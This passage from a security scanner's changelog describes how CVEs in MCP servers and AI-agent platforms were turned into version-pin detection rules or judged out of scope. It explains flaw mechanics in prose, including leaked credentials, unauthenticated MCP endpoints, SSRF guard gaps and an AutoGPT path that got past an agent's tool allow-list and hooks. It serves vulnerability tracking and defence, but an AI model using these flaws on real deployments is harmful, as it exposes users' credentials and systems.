`latest` was v4.0.1. NVD's record names the crate, so `AAK-KNOWN-VULN-001` reports a Cargo.lock
resolving `surrealdb` 3.1.0 to 3.3.5 after `aak update`, measured. CVE-2026-121419 (#1184), another
MCP flaw in 3.1.0 to 3.2.x, stays a feed entry.

### CVE-2026-134289 (not filed): left to the advisory feed

**SurrealDB's `--help` disclosure gets no pin.** GHSA-whfh-76h8-2r66: `surreal start`, `sql`, `import`,
`export`, `ml` and `mcp` print the values of `SURREAL_PASS` and `SURREAL_TOKEN` in their help output,
1.0.0 below 4.0.0. It is in the command line's argument definitions, not on the MCP surface, and
every command that takes the password has it. NVD's record names the crate: `AAK-KNOWN-VULN-001`
reports a Cargo.lock resolving `surrealdb` from 1.0.0 to 3.3.5 at MEDIUM after `aak update`, measured
with the saved record. An image tag is not read for it.

### CVE-2026-135747 (not filed): new pin 2026-11-26

**The Apache IoTDB MCP Server gets `AAK-MCP-IOTDB-CVE-2026-135747-001`: PyPI `iotdb-mcp-server`
below 0.3.0, LOW.** The server logged its connection settings, password included, as it started.
The CNA record names the PyPI package by its packageURL, and PyPI has two releases of it. Read in
both wheels: 0.2.0 logs `IoTDB Config: {db_config}` with `config.password` in the dictionary, and
0.3.0, published on the day the record was, logs `config.safe_dict()`, which masks it. `latest` was
0.3.0, so a stated version is required. NVD, the CVE record and GitHub give no score and the ASF
rates it low, so the rule is LOW. `AAK-KNOWN-VULN-001` reads an unscored record as MEDIUM and
reports 0.2.0 as well after `aak update`, measured with NVD's record; it stands down only for a
finding at its own severity or above. The README's launch is `uv --directory <clone> run
server.py`, and its container is one the reader builds, so neither states a version. Docker Hub has
no `apache/iotdb-mcp-server`, and npm has no package of this name.

### CVE-2026-135162 (not filed): new image pin 2026-11-26

**Sim gets `AAK-MCP-SIM-CVE-2026-135162-001`: the image `ghcr.io/simstudioai/simstudio` from 0.5.61
below 0.9.41, MEDIUM.** A workspace member with `write` could set `isPublic` on a workflow MCP
server, and a public one answers `/api/mcp/serve/{serverId}` with no credential. That is Sim's own
MCP server, the line the self-hosted apps of 2026-11-11 drew. Read in the source at the tags:
neither `workflow-servers` route mentions `isPublic` at v0.5.60; both write it under
`withMcpAuth('write')` at v0.5.61 and v0.9.40, and the serve route skips its check for a public
server; v0.9.41 passes `allowVisibilityChange: permission === 'admin'` (3b6be5cd, in v0.9.41 and
not v0.9.40). GHCR tags each release `vX.Y.Z`, with `-amd64` and `-arm64` builds, and has no
v0.5.60. `latest` was the v0.9.66 digest. The project's Helm chart names the repository
`simstudioai/simstudio` and sets the registry elsewhere, so the rule has a row for that name too;
Docker Hub has no such repository for it to confuse.

### CVE-2026-135432 (not filed): new image pin 2026-11-26

**Sdcb Chats gets `AAK-MCP-SDCBCHATS-CVE-2026-135432-001`: the Docker Hub image `sdcb/chats` from
1.7.0 below 1.17.1, MEDIUM.** The endpoint that lists the users assigned to an MCP server returned
each one's `CustomHeaders`, tokens included, to any of them. It is the app's own MCP code
(`McpController.cs`), so it is pinned. NVD and the CNA start at 1.10.0, which is where the file
moved to `src/BE/web`. Read in the source at the tags: the controller is absent at 1.6.9.30, and
1.7.0.154, 1.9.1.416, 1.10.0.522 and 1.17.0.772 carry the same endpoint behind the same
`ApplyAdminFilter`, so the range starts at 1.7.0; 1.17.1.799 asks for the owner or an administrator
(776a065b). Docker Hub tags `X.Y.Z`, `X.Y.Z.BUILD` and `X.Y`; `latest` and `1.17` were the 1.17.1
digest. A tag is judged by three numbers, so `1.17.0.791-linux-x64`, which the project's CI built
from the fix commit, is reported, and the 2.0.0 previews before the fix are not; the rule says
both.

### CVE-2026-133853 (not filed): new image pin 2026-11-26

**FlowIntel gets `AAK-MCP-FLOWINTEL-CVE-2026-133853-001`: the image `ghcr.io/flowintel/flowintel`
from 3.2.0 below 4.1.0, `latest` included, MEDIUM.** The chatbot is an MCP client with one session
for every user, so one user's call could run under another's API key. The record says "prior to
4.1.0" with no lower bound. Read in the source at the tags: `app/chatbot/chatbot_core.py` is absent
at 3.1.0; 3.2.0 starts one session with the first caller's key; 3.3.0 and 4.0.0 also write
`FLOWINTEL_API_KEY` into the process environment and swap the session when the key changes; main
has neither since 9eec395c (2026-11-17). 4.1.0 had no tag, release or image on 2026-11-26, and
`latest` was the 4.0.0 digest. FlowIntel is on neither npm nor PyPI. The chatbot is off unless
`ENABLE_CHATBOT` is set, which no tag shows, and the rule says so.

### CVE-2026-130178 and CVE-2026-133448 (not filed): new image pin 2026-11-26

**The AutoGPT Platform gets `AAK-AUTOGPT-CVE-2026-130178-001`: the Docker Hub image
`significantgravitas/autogpt` from 0.7.1 below 0.9.0, HIGH, for both records.** CVE-2026-133448 is
in the agent itself: the Claude Code CLI read a leading `/` and any `@path` in chat text before the
model did, outside AutoPilot's tool allow-list and PreToolUse hooks. CVE-2026-130178 is the guard
its blocks, MCP client and web fetch send their hosts through, which let `::` and other IPv6 forms
by. Both advisories (GHSA-hf7q-6hwp-f6v2, GHSA-3c7g-v5hv-wwv4) name this image, 0.7.1 up to 0.9.0,
and one release fixes both, so they share a rule at the graver band. It is not an MCP surface and
carries no MCP id. Read in the source at the platform tags: at v0.7.1 and v0.8.4 `request.py` lists
no `::/128`, and neither `copilot/sdk/service.py` nor `blocks/orchestrator.py` passes
`verbatim_prompts`; v0.9.0 does both. The images' labels name those tags' commits. v0.7.1 is the
oldest release tag on Docker Hub and `latest` was the v0.12.0 digest. The vendor says the image
binds its internal services to IPv4 loopback, so the SSRF finds something only where a deployment
puts it there, which the rule says. `significantgravitas/auto-gpt` and PyPI's `agpt` are AutoGPT
Classic, and PyPI's and npm's `autogpt` are other projects.

### CVE-2026-136133 (not filed): out of scope

**NocoDB's password reset is not its MCP code.** GHSA-5j6g-x3j9-jwvr: `passwordForgot` in the users
service deletes the account's refresh tokens and OAuth grants when a reset is asked for, so anyone
who knows an address signs that user out. MCP clients lose their authorization with the rest of the
OAuth grants, which is how the watcher's keyword matched, and NocoDB's MCP server (`src/mcp`) is
not involved, the line Vikunja and ByteStash drew. Read at the tags: 2026.10.1 makes both calls,
2026.10.2 neither; the advisory's "2026.10.1" as the fix is wrong and NVD's 2026.10.2 is right. OSV
ranges a git commit and no package, and NVD's record maps to none, so `AAK-KNOWN-VULN-001` does not
report npm `nocodb` (which stops at 0.301.3) after `aak update`, measured. A flaw in `src/mcp`
would reopen it: Docker Hub tags `nocodb/nocodb` by release.

### CVE-2026-18399 (not filed): out of scope

**The Mattermost releases affected ship no MCP code for this flaw to be in.** MMSA-2026-00750: the
GitLab plugin did not hold the permalink code preview, or the `get_projects` MCP tool, to the
configured GitLab group. The server images carry that plugin prepackaged, so its release decides.
Read in the server's Makefile at the tags: v11.7.0 to v11.7.11 package the plugin at 1.12.1 to
1.12.3, and v11.10.0 to v11.10.2, v11.11.0 and v11.11.1 at 1.13.0; v11.7.12 packages 1.12.4,
v11.10.3 and v11.11.2 1.13.1, and v12.0.0 2.0.0. Read in the plugin's source at its tags:
1.12.1, 1.12.2, 1.12.3 and 1.13.0 have no `get_projects` and no MCP file, only the permalink preview
without the check, which 1.12.4 and 1.13.1 add. `server/mcp_tools.go` first appears at 2.0.0-rc1,
where `GetProject` already calls `checkGroup` (MM-70042). Mattermost's agents plugin, at 2.6.1 (in
v11.11.1) and 2.9.0 (in v12.0.0), has no such tool.
What an affected image exposes is a chat feature, so a rule here would claim an MCP flaw the tag
does not have. v11.8.5 packages 1.12.2 and v11.9.2 1.13.0, plugin releases with the same gap, though
the record lists neither line as affected. The images were not opened. A flaw in the plugin's MCP
tools (server 12.0.0 on) or in the agents plugin's MCP code would reopen it: Docker Hub tags both
editions by release.

### CVE-2026-77350, CVE-2026-77349, CVE-2026-77389 and CVE-2026-77390 (not filed): out of scope

**pmo-platform is installed from a clone, and no file AAK reads states its version.** Its README
installs it with `git clone` and `./install.sh`, which copies its hooks into the workspace's
`.claude/hooks/` and registers them in `.claude/settings.json` by path. It is on neither npm nor
PyPI, its releases carry no assets, and the trees at v3.48, v3.69, v3.72, v3.73 and v5.14 hold no
`.claude-plugin/` directory or marketplace manifest, so no plugin reference names a release, which
is the one thing `marketplace_manifest.py` could have read. `_RepoPin` reads a three-part release
tag in a package manifest or MCP config; this is no package, and its tags are `v3.69`, `v3.73`. A
version notice in its hooks reads a `.version` text file kept beside them, which AAK does not read
and could not trust: the source's `.version` says v3.68 at v3.69 and v3.69 at the fixing v3.69.1.
The flaws are four hooks that allow a call when `/usr/bin/jq` is missing (CVE-2026-77350, fixed in
3.69.1), two warning hooks that skip a check (CVE-2026-77389, fixed in 3.73) and the local
evaluation viewer (CVE-2026-77349, fixed in 3.69.1, and CVE-2026-77390, fixed in 3.73). A plugin
manifest, or a registry package, would reopen them.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-119346 | 6.0 | `next` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 15.0.0 up to 15.5.29 and 16.0.0 up to 16.4.5, measured. No pin. | not filed |
| CVE-2026-119347 | 6.9 | `next` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 15.0.0 up to 15.5.29 and 16.0.0 up to 16.4.5, measured. No pin. | not filed |
| CVE-2026-119348 | 6.3 | `next` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 15.5.29 and 16.0.0 up to 16.4.5, measured. No pin. | not filed |
| CVE-2026-119349 | 6.3 | `next` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 16.0.0 up to 16.4.5, measured. No pin. | not filed |
| CVE-2026-119350 | 6.3 | `next` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 16.4.0 up to 16.4.5, measured. No pin. | not filed |
| CVE-2026-119351 | 6.3 | `next` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 16.2.0 up to 16.4.5, measured. No pin. | not filed |
| CVE-2026-130750 | 6.2 | `network-ai` (npm) | **New pin** `AAK-MCP-NETWORKAI-CVE-2026-130750-001` (MEDIUM): 5.11.0 up to 5.17.2, a stated version required. | not filed |
| CVE-2026-130796 | 8.2 | `flowise` (npm), `flowiseai/flowise` (image) | **New pin and image pin** `AAK-MCP-FLOWISE-CVE-2026-130796-001` (HIGH): from 3.1.3, presence-only, `latest` included; 3.1.4 is the last release. | not filed |
| CVE-2026-134311 | 6.8 | `better-auth` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 1.3.0 up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, measured. No pin. | not filed |
| CVE-2026-134312 | 5.9 | `better-auth` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 0.4.9 up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, measured. No pin. | not filed |
| CVE-2026-134313 | 6.8 | `better-auth`, `@better-auth/kysely-adapter`, `@better-auth/drizzle-adapter` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.7.16 (the adapters from 1.5.0-beta.9) and 1.8.0-beta.0 up to 1.8.0-beta.5, measured. No pin. | not filed |
| CVE-2026-134314 | 4.8 | `better-auth` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 1.3.7 up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, measured. No pin. | not filed |
| CVE-2026-134315 | 6.4 | `better-auth` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 1.4.0 up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, measured. No pin. | not filed |
| CVE-2026-134318 | 4.9 | `better-auth` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 1.5.5 up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, measured. No pin. | not filed |
| CVE-2026-134320 | 3.1 | `@better-auth/passkey`, `better-auth` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports the passkey package from 1.4.0-beta.16 up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, and `better-auth` 1.2.0-beta.18 up to 1.4.0, at MEDIUM, measured. No pin. | not filed |
| CVE-2026-134321 | 4.2 | `better-auth`, `@better-auth/passkey` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports `better-auth` from 0.8.1-beta.5 and the passkey package from 1.6.25, each up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, measured. No pin. | not filed |
| CVE-2026-134322 | 8.1 | `better-auth` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 0.4.12-beta.7 up to 1.7.16 and 1.8.0-beta.0 up to 1.8.0-beta.5, at HIGH, measured. No pin. | not filed |
| CVE-2026-135287 | 5.4 | `litellm` (PyPI) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 1.62.4 up to 1.84.0, measured. No pin; not the proxy's MCP path. | not filed |
| CVE-2026-83816 | 8.1 | `codewhale` (npm) | **New pin** `AAK-CODEWHALE-CVE-2026-83816-001` (HIGH): below 0.9.0, a stated version required; the flaw arrives in 0.8.60. | not filed |
| CVE-2026-83817 | 7.5 | `codewhale` (npm) | **New pin**, the same rule `AAK-CODEWHALE-CVE-2026-83816-001`: below 0.9.0, every release under the name. | not filed |
| CVE-2026-77312 | 10.0 | `flyto-core` (PyPI) | **New pin** `AAK-MCP-FLYTO-CVE-2026-77312-001` (CRITICAL): below 2.26.8, a stated version required. | not filed |
| CVE-2026-77313 | 7.1 | `flyto-core` (PyPI) | The same pin as CVE-2026-77312, `AAK-MCP-FLYTO-CVE-2026-77312-001`: fixed in 2.26.8. | not filed |
| CVE-2026-77314 | 6.3 | `flyto-core` (PyPI) | The same pin as CVE-2026-77312, `AAK-MCP-FLYTO-CVE-2026-77312-001`: fixed in 2.26.8. | not filed |
| CVE-2026-77315 | 8.5 | `flyto-core` (PyPI) | The same pin as CVE-2026-77312, `AAK-MCP-FLYTO-CVE-2026-77312-001`: fixed in 2.26.8. | not filed |
| CVE-2026-77316 | 7.1 | `flyto-core` (PyPI) | The same pin as CVE-2026-77312, `AAK-MCP-FLYTO-CVE-2026-77312-001`: fixed in 2.26.8. | not filed |
| CVE-2026-114494 | 7.8 | `codebase-memory-mcp` (npm, PyPI) | **New pin** `AAK-MCP-CODEBASEMEMORY-CVE-2026-114494-001` (HIGH): below 0.9.0, a stated version required. | not filed |
| CVE-2026-114495 | 7.8 | `codebase-memory-mcp` (npm, PyPI) | The same pin as CVE-2026-114494, `AAK-MCP-CODEBASEMEMORY-CVE-2026-114494-001`: from 0.6.1, fixed in 0.9.0. | not filed |
| CVE-2026-114496 | 5.5 | `codebase-memory-mcp` (npm, PyPI) | The same pin as CVE-2026-114494, `AAK-MCP-CODEBASEMEMORY-CVE-2026-114494-001`: fixed in 0.9.0. | not filed |
| CVE-2026-114499 | 5.5 | `codebase-memory-mcp` (npm, PyPI) | **New pin** `AAK-MCP-CODEBASEMEMORY-CVE-2026-114499-001` (MEDIUM): below 0.10.0, a stated version required. | not filed |
| CVE-2026-114497 | 5.5 | `codebase-memory-mcp` (npm, PyPI) | The same pin as CVE-2026-114499, `AAK-MCP-CODEBASEMEMORY-CVE-2026-114499-001`: fixed in npm's 0.9.1-rc.1 and PyPI's 0.10.0. | not filed |
| CVE-2026-62964 | 7.8 | `github.com/zzet/gortex` (Go) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports a go.mod requiring it below v0.55.0, HIGH. No pin. | not filed |
| CVE-2026-129995 | 8.8 | `mcp-ssh-manager` (npm) | **New pin** `AAK-MCP-SSHMANAGER-CVE-2026-129995-001` (HIGH): below 3.8.5, a stated version required. | #1280 |
| CVE-2026-77383 | 8.7 (4.0) | `mcp-ssh-manager` (npm) | The same pin as CVE-2026-129995, `AAK-MCP-SSHMANAGER-CVE-2026-129995-001`: fixed in 3.6.7, below its floor. | not filed |
| CVE-2026-75518 | 4.8 (4.0) | `@apireno/domshell` (npm) | **New pin** `AAK-MCP-DOMSHELL-CVE-2026-75518-001` (MEDIUM): below 2.0.8, a stated version required. | not filed |
| CVE-2026-75612 | 7.5 | `velesnitski/yt-mcp` (GitHub repository, Docker Hub image) | **New pin** `AAK-MCP-YTMCP-CVE-2026-75612-001` (HIGH): a repository reference naming a release below v1.18.1, and the image at `1.7.0` or `latest`. | not filed |
| CVE-2026-63129 | 8.8 | `@connorbritain/mssql-mcp-server`, `-core`, `-reader`, `-writer` (npm) | **New pin** `AAK-MCP-MSSQL-CVE-2026-63129-001` (HIGH): server and core below 0.6.0, reader and writer below 0.5.0, a stated version required. | not filed |
| CVE-2026-76807 | 9.3 | `@doist/todoist-mcp` (npm) | **New pin** `AAK-MCP-TODOIST-CVE-2026-76807-001` (CRITICAL): 9.0.0 up to 10.3.3, a stated version required. `@doist/todoist-ai`, its earlier name, is a stated limitation. | not filed |
| CVE-2026-77283 | 8.8 | `obsidian-sync-mcp` (npm, image `ghcr.io/es617/obsidian-sync-mcp`) | **New pin** `AAK-MCP-OBSIDIANSYNC-CVE-2026-77283-001` (HIGH): below 0.5.7, a stated version or tag required. | #1278 |
| CVE-2026-133161 | 7.5 | `pydantic-ai-harness` (PyPI) | **New pin** `AAK-PYDANTICAI-HARNESS-CVE-2026-133161-001` (HIGH): 0.4.0 up to 0.70.0, a stated version required. Not an MCP surface. | not filed |
| CVE-2026-77318 | 7.3 | `jupyter-mcp-server` (PyPI, image `datalayer/jupyter-mcp-server`) | **New pin** `AAK-MCP-JUPYTER-CVE-2026-77318-001` (HIGH): 0.5.0 up to 1.0.3, a stated version or tag required. CVE-2026-77359 stays on `AAK-DNS-REBIND-003`. | not filed |
| CVE-2026-133505 | 5.9 | `pydantic-ai`, `pydantic-ai-slim` (PyPI) | **New pin** `AAK-PYDANTICAI-CVE-2026-133505-001` (MEDIUM): 1.50.0 up to 1.107.10 and 2.0.0 up to 2.66.0, a stated version required. Not an MCP surface. | not filed |
| CVE-2026-77329 | 8.8 | Tapo MCP server (image `ghcr.io/mihai-dinculescu/tapo-mcp`) | **New image pin** `AAK-MCP-TAPO-CVE-2026-77329-001` (HIGH): 0.3.1 up to 0.5.0. The `tapo` client library is not pinned. | #1279 |
| CVE-2026-130901 | 5.3 | `awslabs.document-loader-mcp-server` (PyPI) | **New pin** `AAK-MCP-AWSDOCLOADER-CVE-2026-130901-001` (MEDIUM): 1.0.10 up to 1.0.21, a stated version required. | not filed |
| CVE-2026-134803 | 8.1 | `@bytebase/dbhub` (npm, image `bytebase/dbhub`) | **New pin** `AAK-MCP-DBHUB-CVE-2026-134803-001` (HIGH): 0.18.0 up to 1.7.0, read in the tarballs, a stated version or tag required. The record has no lower bound. | not filed |
| CVE-2026-134817 | 7.1 | `mcp-server-kubernetes` (npm, image `flux159/mcp-server-kubernetes`) | **New pin** `AAK-MCP-K8S-CVE-2026-134817-001` (HIGH): 0.3.0 up to 4.1.10, a stated version or tag required. The record says 4.2.0; npm's 4.1.10 has the fix. | not filed |
| CVE-2026-133632 | 7.8 | `astro-airflow-mcp` (PyPI) | **New pin** `AAK-MCP-ASTROAIRFLOW-CVE-2026-133632-001` (HIGH): 0.5.0 up to 0.9.2, a stated version required. | not filed |
| CVE-2026-134465 | 5.8 | `mcp-server-git` (PyPI) | **New pin** `AAK-MCP-SERVERGIT-CVE-2026-134465-001` (MEDIUM): below 2026.10.28, a stated version required. | not filed |
| CVE-2026-134492 | 2.3 | `mcp-server-fetch` (PyPI) | **New pin** `AAK-MCP-SERVERFETCH-CVE-2026-134492-001` (LOW): 2026.10.10 up to 2026.11.11, a stated version required. | not filed |
| CVE-2026-135614 | 5.5 | `awslabs.ecs-mcp-server` (PyPI) | **New pin** `AAK-MCP-AWSECS-CVE-2026-135614-001` (MEDIUM): below 0.1.36, a stated version required. | not filed |
| CVE-2026-136441 | 9.8 | `@bytebase/dbhub` (npm, image `bytebase/dbhub`) | **New pin** `AAK-MCP-DBHUB-CVE-2026-136441-001` (CRITICAL): 0.5.0 up to 0.22.6, read in the tarballs. ZDI names one commit and no fix, so whether later releases are affected is not known. | #1277 |
| CVE-2026-130007 | 7.9 | k8s-mcp-server (reza-gholizade; image `ginnux/k8s-mcp-server`) | **New image pin** `AAK-MCP-K8SMCPSERVER-CVE-2026-130007-001` (HIGH): 1.0.5 up to 1.1.0. A go.mod requiring the module is read by `AAK-KNOWN-VULN-001` after `aak update`. | not filed |
| CVE-2026-130008 | 8.2 | sqlite-mcp (StacklokLabs; image `ghcr.io/stackloklabs/sqlite-mcp/server`) | **New image pin** `AAK-MCP-STACKLOKSQLITE-CVE-2026-130008-001` (HIGH): below 0.1.2, every release. A go.mod requiring the module is read by `AAK-KNOWN-VULN-001` after `aak update`. | not filed |
| CVE-2026-130764 | 7.6 | Obot (image `ghcr.io/obot-platform/obot`) | **New image pin** `AAK-MCP-OBOT-CVE-2026-130766-001` (HIGH): v0.8.0 up to v0.27.0. | not filed |
| CVE-2026-130766 | 8.0 | Obot (image `ghcr.io/obot-platform/obot`) | **New image pin** `AAK-MCP-OBOT-CVE-2026-130766-001` (HIGH): v0.26.0 up to v0.27.0, named in the evidence for those tags. | not filed |
| CVE-2026-130767 | 6.4 | Obot (image `ghcr.io/obot-platform/obot`) | **New image pin** `AAK-MCP-OBOT-CVE-2026-130766-001` (HIGH): v0.9.0 up to v0.27.0, same fix release. | not filed |
| CVE-2026-130768 | 4.1 | Obot (image `ghcr.io/obot-platform/obot`) | **New image pin** `AAK-MCP-OBOT-CVE-2026-130766-001` (HIGH): v0.14.0 up to v0.27.0, same fix release. | not filed |
| CVE-2026-135300 | 7.4 | Pomerium (images `pomerium/pomerium`, `gcr.io/pomerium-io/pomerium`, `pomerium/ingress-controller`) | **New image pin** `AAK-MCP-POMERIUM-CVE-2026-135300-001` (HIGH): v0.30.0 up to v0.34.0. | not filed |
| CVE-2026-54031 | 6.3 | LibreChat (images `librechat`, `librechat-api`) | **New image pin** `AAK-MCP-LIBRECHAT-CVE-2026-54031-001` (MEDIUM): v0.7.9 up to v0.8.8, v0.8.8-rc1 to -rc4 included, and `latest` under `danny-avila`. | not filed |
| CVE-2026-54032 | 6.1 | LibreChat (images `librechat`, `librechat-api`) | **New image pin** `AAK-MCP-LIBRECHAT-CVE-2026-54031-001` (MEDIUM): v0.7.9 alone. The vendor's range is below v0.8.6, but from v0.8.0-rc1 nothing in the source imports the dialog. | not filed |
| CVE-2026-134293 | 8.2 | SurrealDB (image `surrealdb/surrealdb`) | **New image pin** `AAK-MCP-SURREALDB-CVE-2026-134293-001` (HIGH): v3.1.0 up to v4.0.0. A Cargo.lock is read by `AAK-KNOWN-VULN-001` after `aak update`. | not filed |
| CVE-2026-134289 | 4.0 | `surrealdb` (crates.io) | No new rule, no new pin. Reported by `AAK-KNOWN-VULN-001` after `aak update`: 1.0.0 up to 4.0.0, measured. The CLI's `--help`, not MCP. | not filed |
| CVE-2026-134327 | 6.5 | ArcadeDB (images `arcadedata/arcadedb`, `-headless`, `-minimal`) | **New image pin** `AAK-MCP-ARCADEDB-CVE-2026-134327-001` (MEDIUM): 26.3.1 up to 26.11.1. | not filed |
| CVE-2026-134324 | 4.9 | ArcadeDB (images `arcadedata/arcadedb`, `-headless`, `-minimal`) | **New image pin** `AAK-MCP-ARCADEDB-CVE-2026-134327-001` (MEDIUM): 26.3.1 up to 26.11.1; from 26.8.1 where Gremlin is left out. | not filed |
| CVE-2026-134329 | 4.3 | ArcadeDB (images `arcadedata/arcadedb`, `-headless`, `-minimal`) | **New image pin** `AAK-MCP-ARCADEDB-CVE-2026-134327-001` (MEDIUM): 26.4.2 up to 26.11.1; NVD starts at 26.2.1, which has no MCP code. | not filed |
| CVE-2026-134337 | 8.8 | ArcadeDB native builds (image `arcadedata/arcadedb`, `-native` tags) | **New image pin** `AAK-MCP-ARCADEDB-CVE-2026-134337-001` (HIGH): 26.10.1-native and 26.10.2-native, fixed in 26.11.1. | #1281 |
| CVE-2026-135162 | 5.4 | Sim (image `ghcr.io/simstudioai/simstudio`) | **New image pin** `AAK-MCP-SIM-CVE-2026-135162-001` (MEDIUM): from 0.5.61 up to 0.9.41, read in the source at the tags. | not filed |
| CVE-2026-135432 | 6.5 | sdcb Chats (image `sdcb/chats`) | **New image pin** `AAK-MCP-SDCBCHATS-CVE-2026-135432-001` (MEDIUM): from 1.7.0 up to 1.17.1. NVD starts at 1.10.0; the endpoint is the same at 1.7.0. | not filed |
| CVE-2026-133853 | 6.0 | FlowIntel (image `ghcr.io/flowintel/flowintel`) | **New image pin** `AAK-MCP-FLOWINTEL-CVE-2026-133853-001` (MEDIUM): from 3.2.0, `latest` included, up to 4.1.0, which is not published. | not filed |
| CVE-2026-130178 | 7.7 | AutoGPT Platform (image `significantgravitas/autogpt`) | **New image pin** `AAK-AUTOGPT-CVE-2026-130178-001` (HIGH): from 0.7.1 up to 0.9.0. | not filed |
| CVE-2026-133448 | 7.1 | AutoGPT Platform (image `significantgravitas/autogpt`) | **New image pin** `AAK-AUTOGPT-CVE-2026-130178-001` (HIGH): the same range and fix as CVE-2026-130178, one rule for both. | not filed |
| CVE-2026-135747 | n/a | `iotdb-mcp-server` (PyPI) | **New pin** `AAK-MCP-IOTDB-CVE-2026-135747-001` (LOW, the ASF's rating): below 0.3.0, a stated version required. `AAK-KNOWN-VULN-001` reports it too after `aak update`. | not filed |
| CVE-2026-136133 | 5.3 | NocoDB (image `nocodb/nocodb`, npm `nocodb`) | **Out of scope**: the password reset of an app that also serves MCP, not its MCP code. Fixed in 2026.10.2. | not filed |
| CVE-2026-18399 | 4.3 | Mattermost (images `mattermost/mattermost-team-edition` and `mattermost/mattermost-enterprise-edition`) | **Out of scope**: its GitLab plugin's permalink preview. The MCP tool the record names is not in the releases it affects. Fixed in 11.7.12, 11.10.3, 11.11.2 and 12.0.0. | not filed |
| CVE-2026-77350 | 7.3 | pmo-platform (a git clone and `./install.sh`) | **Out of scope**, non-pinnable: no file AAK reads states its version. Fixed in 3.69.1. | not filed |
| CVE-2026-77349 | 5.0 | pmo-platform (a git clone and `./install.sh`) | **Out of scope**, non-pinnable, on the same basis. Fixed in 3.69.1. | not filed |
| CVE-2026-77389 | 2.0 | pmo-platform (a git clone and `./install.sh`) | **Out of scope**, non-pinnable, on the same basis. Fixed in 3.73. | not filed |
| CVE-2026-77390 | 5.9 | pmo-platform (a git clone and `./install.sh`) | **Out of scope**, non-pinnable, on the same basis. Fixed in 3.73. | not filed |

CVSS is NVD's CVSS 3.1 score where it has one, and its CVSS 4.0 score, marked (4.0), where it has no other. CVE-2026-135747 has no score; the rule takes the Apache Software Foundation's "low".

## 2026-11-25 (v0.6.37): #1258 to #1267, four new version pins, two new image pins, one record left to the advisory feed and three out of scope

The watcher filed these ten between 15 and 17 Nov. Each is read here on 2026-11-25 against NVD's
API record, its CVE record, the vendor's advisory where there is one, OSV, and the published
artifacts or the source at its git tags. NVD's records are saved unedited under
tests/fixtures/nvd_cna and OSV's under tests/fixtures/osv. Each claim is measured with the scanner
on a firing fixture and a negative one (tests/test_cve_batch_2026_11_25.py).

### CVE-2026-115563 (#1260): new pin 2026-11-25

**The MCP Python SDK's OAuth client gets `AAK-MCP-SDK-CVE-2026-115563-001`: PyPI `mcp` from 1.9.1
below 1.30.0 and from 2.0.0 below 2.2.0, HIGH.** GHSA-qx49-fqc8-xw99: the client let the MCP server
it connected to decide where its OAuth credentials went, because the metadata's `issuer` was not
checked on every discovery path and stored credentials were not bound to an authorization server.
Read in the wheels: 1.9.0 has no `OAuthClientProvider` and 1.9.1 does; 1.29.1 has no issuer check;
2.0.0 and 2.1.1 have `validate_metadata_issuer`, which the path with no protected resource metadata
meets only after it has taken the server's own metadata; 1.30.0 and 2.2.0 work out the expected
issuer before any metadata is fetched. The MEDIUM rule `AAK-MCP-SDK-CVE-2026-59951-001` has the
same floors for other flaws, and the vendor scores this one HIGH, so it gets a rule of its own and
an affected release is reported by both. On a fixed release the two unattended providers still
follow the server until the caller passes `issuer=`, which the remediation says and no version can
show. PyPI's `latest` was 2.3.0, so a stated version is required.

### CVE-2026-126816 (#1263): new pin 2026-11-25

**The AWS Pricing MCP Server gets `AAK-MCP-AWSPRICING-CVE-2026-126816-001`: PyPI
`awslabs.aws-pricing-mcp-server` below 1.0.31, and `awslabs.cost-analysis-mcp-server` at any
version, MEDIUM.** GHSA-mqm3-w68j-75mw and AWS bulletin 2026-184: the cost report tool wrote to
whatever `output_file` the caller named, under a tool annotated read-only. Read in the wheels:
1.0.4 and 1.0.30 open the path as given, and 1.0.31 resolves it inside
`AWS_PRICING_MCP_OUTPUT_DIR`, refuses `..` and corrects the annotation. The deprecated
cost-analysis package has the same call at 0.1.1 and at 1.0.5, its last release, and AWS says no
patched release will be published, so it is presence-only on the same rule. The pricing server's
`latest` was 1.1.2, so a stated version is required there.

### CVE-2026-126681 (#1265): new pin 2026-11-25

**The Timestream for InfluxDB MCP Server gets `AAK-MCP-TIMESTREAM-CVE-2026-126681-001`: PyPI
`awslabs.timestream-for-influxdb-mcp-server` from 0.0.12 below 0.0.19, MEDIUM.** GHSA-2f9r-g4f3-wc2j
and AWS bulletin 2026-185: a tool call that names only a `url` made the server connect there with
its configured InfluxDB token. NVD's text has no lower bound; the CNA's range and the code start at
0.0.12, where `resolve_influxdb_config` first falls back to `INFLUXDB_TOKEN` (0.0.11 requires the
caller's token). 0.0.18 is the last affected release, PyPI has no 0.0.17, and 0.0.19 refuses to mix
the server's credentials with a caller's parameters. `latest` was 0.1.4.

### CVE-2026-68934 (#1266): new pin 2026-11-25

